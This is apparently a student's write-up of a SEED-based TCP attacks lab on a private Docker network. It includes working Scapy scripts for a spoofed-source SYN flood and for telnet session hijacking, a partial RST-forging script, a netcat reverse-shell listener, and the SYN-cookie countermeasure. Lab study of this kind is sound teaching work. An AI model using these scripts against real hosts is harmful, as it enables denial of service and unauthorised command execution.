# Lab 04 — TCP Attacks

**Course:** Network Security and Defense
**Goal:** Attack the TCP stack where it is weakest — the three-way handshake and mid-session trust. Execute a TCP SYN flood, a TCP RESET attack, and (extra credit) session hijacking that escalates to a reverse shell — then examine the kernel countermeasures that stop them.

This write-up documents the commands run and results captured in the screenshots under `assets/`. The environment is based on the [SEED Labs](https://seedsecuritylabs.org/Labs_20.04/Networking/TCP_Attacks/) TCP attacks lab, with scripts from the [SEED book code](https://github.com/kevin-w-du/BookCode).

## Objectives

1. Deploy the lab network: victim (10.9.0.5) and user hosts on `10.9.0.0/24`.
2. Execute a TCP SYN flood with random spoofed sources and observe the victim's half-open connection queue.
3. Test TCP SYN cookies as a countermeasure.
4. Run a TCP RESET attack against a live telnet session.
5. (Extra credit) Hijack a telnet session and inject commands — then turn the hijack into a reverse shell.

## Environment

Docker Compose network with four containers: `victim-10.9.0.5`, `user1-10.9.0.6`, `user2-10.9.0.7`, and `seed-attacker` (host networking, so the SEED VM itself acts as the attacker at 10.9.0.1). This session's bridge interface was `br-5275d753404c`.

```
                 10.9.0.0/24  (net-10.9.0.0)
 ┌───────────────┐ ┌───────────────┐ ┌───────────────┐
 │    Victim     │ │     User1     │ │     User2     │
 │ victim-10.9.0.5│ │ user1-10.9.0.6│ │ user2-10.9.0.7│
 └───────────────┘ └───────────────┘ └───────────────┘
         ▲                                        ▲
         └────────── bridge: br-5275d753404c ─────┘
              SEED VM / seed-attacker (10.9.0.1)
```

The victim runs a telnet server on port 23 — the service under attack throughout the lab.

## Exercise I — Environment Setup

Extracted `Labsetup.zip` to `~/Lab4`, built, and started the stack:

```bash
docker-compose build
docker-compose up
dockps      # list containers
```

![ls output showing docker-compose.yml and volumes](./assets/01-lab-folder-contents.png)

![docker-compose build output](./assets/02-docker-compose-build.png)

![docker-compose up starting the four containers](./assets/03-docker-compose-up.png)

![dockps showing victim, user1, user2, and seed-attacker](./assets/04-dockps-containers.png)

The `volumes/` folder held the attack scripts: `synflood.py`, `reset.py`, and `sessionhijack.py`.

## Exercise II — TCP SYN Flood

Logged into the victim and checked its half-open connection queue limit:

```bash
docksh <victim-container-id>
sysctl -q net.ipv4.tcp_max_syn_backlog
```

![sysctl showing tcp_max_syn_backlog = 128](./assets/06-syn-backlog-default-128.png)

The default backlog was 128. To make the queue fill quickly, it was reduced to 5:

```bash
sysctl -w net.ipv4.tcp_max_syn_backlog=5
```

![tcp_max_syn_backlog reduced to 5](./assets/07-syn-backlog-reduced-5.png)

Before the attack, `netstat -nat` on the victim showed the telnet daemon listening on port 23 and an empty connection table:

![netstat -nat showing telnet LISTEN on port 23](./assets/08-netstat-before-attack.png)

SYN cookies were confirmed disabled for the attack run:

```bash
sysctl -a | grep syncookies    # net.ipv4.tcp_syncookies = 0
```

![syncookies = 0 on the victim](./assets/09-syncookies-default-disabled.png)

### The attack

`synflood.py` fires a relentless stream of SYN packets at the victim's telnet port, each with a **randomly spoofed source IP, source port, and sequence number** — so the victim can never tell the fake handshakes from real ones:

```python
#!/usr/bin/env python3
from scapy.all import IP, TCP, send
from ipaddress import IPv4Address
from random import getrandbits

ip  = IP(dst="10.9.0.5")
tcp = TCP(dport=23, flags='S')
pkt = ip/tcp
while True:
    pkt[IP].src    = str(IPv4Address(getrandbits(32)))  # spoofed source IP
    pkt[TCP].sport = getrandbits(16)                   # random source port
    pkt[TCP].seq   = getrandbits(32)                   # random sequence number
    send(pkt, verbose=0)
```

![synflood.py in the editor](./assets/10-synflood-py.png)

Ran it from the attacker (from the `volumes/` folder — the scripts run where they live):

```bash
sudo python3 synflood.py
```

![synflood.py running on the attacker](./assets/11-synflood-running.png)

Wireshark on the attacker captured the flood — **77,493 packets** in the capture window, nearly all TCP SYNs to `10.9.0.5:23` from random source addresses:

![Wireshark capture of the SYN flood](./assets/12-wireshark-syn-flood.png)

### The result on the victim

The victim's queue filled with half-open connections — every slot in the reduced backlog occupied by a handshake that will never complete:

```bash
netstat -nat
netstat -nat | grep SYN_RECV | wc -l
```

![netstat showing 5 SYN_RECV connections on the victim](./assets/13-netstat-syn-recv-5.png)

Exactly **5 half-open `SYN_RECV` connections** — the queue limit, with spoofed sources like `139.21.124.251` and `124.65.0.62` that don't exist.

User1 then tried to reach the victim's telnet service:

```bash
telnet 10.9.0.5
# telnet: Unable to connect to remote host: Connection timed out
```

![telnet from user1 timing out](./assets/14-telnet-timeout.png)

**The attack worked** — a legitimate user was locked out while the queue was full of fake handshakes. As a troubleshooting check, `ip tcp_metrics flush` was run on user1 to rule out stale connection caching:

![ip tcp_metrics show and flush on user1](./assets/15-tcp-metrics-flush.png)

### The countermeasure: SYN cookies

With the flood still running, SYN cookies were re-enabled on the victim:

```bash
sysctl -w net.ipv4.tcp_syncookies=1
```

![syncookies re-enabled on the victim](./assets/16-syncookies-re-enabled.png)

The difference was immediate: `netstat` now returned **0 `SYN_RECV`** entries — with cookies on, the kernel stops dedicating queue space to half-open handshakes and encodes the connection state into the SYN-ACK itself, so the flood no longer exhausts the backlog. With cookies off the count was 5; with cookies on it was 0.

**Server-side countermeasures for SYN floods:** SYN cookies (demonstrated above), tuning `tcp_max_syn_backlog` to match capacity, and upstream filtering of spoofed-source traffic before it reaches the server.

## Exercise III — TCP RESET Attack

`reset.py` sniffs the subnet for telnet traffic between a chosen client and server, then forges a spoofed TCP RESET packet from the server to kill the client's session:

```python
client   = sys.argv[1]
server   = sys.argv[2]
myFilter = 'tcp and src host {} and dst host {} and src port 23'.format(server, client)
sniff(iface='br-5275d753404c', filter=myFilter, prn=spoof)
```

![reset.py in the editor](./assets/17-reset-py.png)

The `spoof()` callback builds a forged RST packet from the sniffed packet's sequence and acknowledgment numbers and sends it in the reverse direction.

Ran the attack from the attacker's `volumes/` folder:

```bash
python3 reset.py 10.9.0.6 10.9.05
```

(Yes, that's `10.9.05` with a missing digit — the address parser reads it as `10.9.0.5`, so the filter still matched the victim.)

![reset.py running, waiting for telnet packets](./assets/18-reset-py-running.png)

User1 then opened a telnet session to the victim and logged in:

```bash
telnet 10.9.0.5
```

![telnet session from user1 to the victim](./assets/19-telnet-session.png)

Wireshark captured the telnet traffic flowing between 10.9.0.5 and 10.9.0.6 while the attack program was armed:

![Wireshark capture of the telnet session traffic](./assets/20-wireshark-telnet-traffic.png)

In this run, the session stayed connected — the client was not disconnected by the forged reset. A blind RST only tears down a session if it lands with a valid sequence number for the connection; this capture shows the telnet traffic continuing, and no RST taking effect before the capture ended.

**Countermeasure for TCP RESET attacks:** the same randomness that makes attacks hard — an unpredictable initial sequence number (and modern TCP's stricter RST validation, which ignores resets outside the receive window) makes blind injection far less reliable. The lesson cuts both ways: a weak sequence number implementation is what makes this attack work at all.

## Exercise IV — TCP Session Hijacking (extra credit)

A telnet session was opened in the reverse direction — client 10.9.0.5 connecting to server 10.9.0.6:

```bash
# on the victim container
telnet 10.9.0.6
```

![telnet session from 10.9.0.5 to 10.9.0.6](./assets/21-telnet-reverse-session.png)

Then `sessionhijack.py` (adapted from `reset.py`) ran on the attacker. Instead of forging a RST, its `spoof()` callback waits for a packet from the telnet server, computes the session's next sequence and acknowledgment numbers, and **injects a command into the live session**:

```python
def spoof(pkt):
    old_ip  = pkt[IP]
    old_tcp = pkt[TCP]
    tcp_len = old_ip.len - old_ip.ihl*4 - old_tcp.dataofs*4   # TCP data length

    newseq = old_tcp.ack + 10
    newack = old_tcp.seq + tcp_len

    ip  = IP(src=old_ip.dst, dst=old_ip.src)
    tcp = TCP(sport=old_tcp.dport, dport=old_tcp.sport,
              flags="AP", seq=newseq, ack=newack)
    data = "\n/bin/ls\n"

    pkt = ip/tcp/data
    send(pkt, verbose=0)
    quit()

cli = sys.argv[1]
srv = sys.argv[2]
myFilter = 'tcp and src host {} and dst host {} and src port 23'.format(srv, cli)
sniff(iface='br-5275d753404c', filter=myFilter, prn=spoof)
```

![sessionhijack.py running, printing the forged packet](./assets/22-sessionhijack-running.png)

![sessionhijack.py source, part 1](./assets/23-sessionhijack-code-1.png)

![sessionhijack.py source, part 2](./assets/24-sessionhijack-code-2.png)

The injected payload `\n/bin/ls\n` executes on the hijacked session — visible in the Scapy packet dump printed by the script, with the data field carrying the command and the `PA` (PUSH-ACK) flags set.

**Countermeasure:** session hijacking works because telnet traffic is cleartext and TCP sequence numbers are guessable — encryption (SSH/TLS) blinds the attacker to both the session contents and the sequence state.

## Exercise V — Reverse Shell via Session Hijacking (extra credit)

The hijacking technique was extended: instead of injecting `/bin/ls`, the injected command makes the victim connect back to a netcat listener on the attacker, turning the hijacked session into an interactive shell. A listener was opened on the attacker:

```bash
nc -lnv 9090
```

The listener caught the callback:

```
Listening on 0.0.0.0 9090
Connection received on 10.9.0.5 54828
seed@f5b75cab8a10:~$
```

![netcat listener receiving a reverse shell from the victim](./assets/25-reverse-shell.png)

A full interactive shell on the victim, delivered through nothing but a sniffed telnet session and a forged packet — no credentials, no exploit, just TCP's trust model.

## Cleanup

Tore the environment down and confirmed nothing was left running:

```bash
docker-compose down
docker ps      # empty
```

![docker ps after docker-compose down showing no containers](./assets/26-docker-ps-after-teardown.png)

## Takeaways

- The SYN flood showed how a protocol's own bookkeeping becomes its weakness: half-open handshakes consumed every queue slot (exactly 5 SYN_RECV) and locked out a legitimate user — and one sysctl flag (`tcp_syncookies=1`) dropped that count to 0.
- Running the attack with and without the countermeasure made the defense concrete instead of theoretical — watching the queue go from full to empty is the best explanation of SYN cookies I've seen.
- The RESET attack run was a live lesson in its own limitation: a forged RST only works with valid sequence numbers, and in this capture the session survived it.
- Session hijacking and the reverse shell showed how a cleartext protocol plus predictable sequence numbers escalates from "annoyance" to full interactive access on the victim.
- Honestly, the hardest part was understanding what the attack scripts were doing behind the scenes — I made sense of most of it (the filter, the seq/ack math), and writing it up is how I closed the gaps.

## Acknowledgments

The environment and scripts are adopted from the SEED Labs 2.0 TCP attacks lab (see the [original lab](https://seedsecuritylabs.org/Labs_20.04/Networking/TCP_Attacks/) and the [SEED book code](https://github.com/kevin-w-du/BookCode)). The lab work, observations, and write-ups are my own.
